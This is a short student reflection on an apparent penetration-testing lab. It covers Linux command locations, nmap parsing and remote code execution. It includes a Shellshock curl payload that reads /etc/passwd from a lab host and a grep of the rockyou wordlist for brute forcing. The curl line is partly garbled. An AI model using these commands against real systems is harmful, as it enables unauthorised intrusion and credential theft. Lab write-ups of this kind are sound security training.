Locations of commands: 
/bin for various basic commands
/sbin for commands like if config

This exercise pushed me in my command knowledge. I had a hard time knowing where commands were stored in the directories, it took a good bit of research and questions to find out where these commands were stored. 
I parsed the nmap results using my own namp documentation.

To do remote code execution, we used curl and the directories of the target system to remotely execute code. 

We generated the password list with this command: 
`curl -H 'User-Agent: () { :; } echo ; echo ; /bin/cat /etc/passwd' bash -s : '' http://10.0.5.23/cgi-bing/status `

When it comes to using that file to brute force, we reduced the size of the file with 
`cat rockyou2.txt | grep -i "samwise" > passwds.txt `

We can move files using python with the following command:
`shutil.move('old_directory/test_file.txt', 'new_directory/test_file.txt')`

##  Problem Areas

I think that my major problem here was knowing where commands were located at the directory level. I had a hard time figuring that out, so some extra research could be needed.


